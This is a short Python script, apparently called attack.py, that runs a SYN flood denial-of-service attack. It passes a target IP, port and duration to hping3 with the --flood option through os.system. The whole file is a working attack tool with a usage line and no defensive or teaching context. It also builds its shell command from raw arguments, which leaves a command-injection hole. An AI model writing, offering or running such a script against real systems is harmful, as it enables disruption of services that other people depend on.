#!/usr/bin/env python3
import os
import sys

def syn_flood(target_ip, target_port=80, duration=10):
    print("Starting SYN Flood to {}:{}".format(target_ip, target_port))
    os.system("timeout {} hping3 -S -p {} --flood {}".format(duration, target_port, target_ip))
    print("Attack complete")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 attack.py <target_ip> [port] [duration_seconds]")
        sys.exit(1)
    
    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    duration = int(sys.argv[3]) if len(sys.argv) > 3 else 10

    syn_flood(target, port, duration)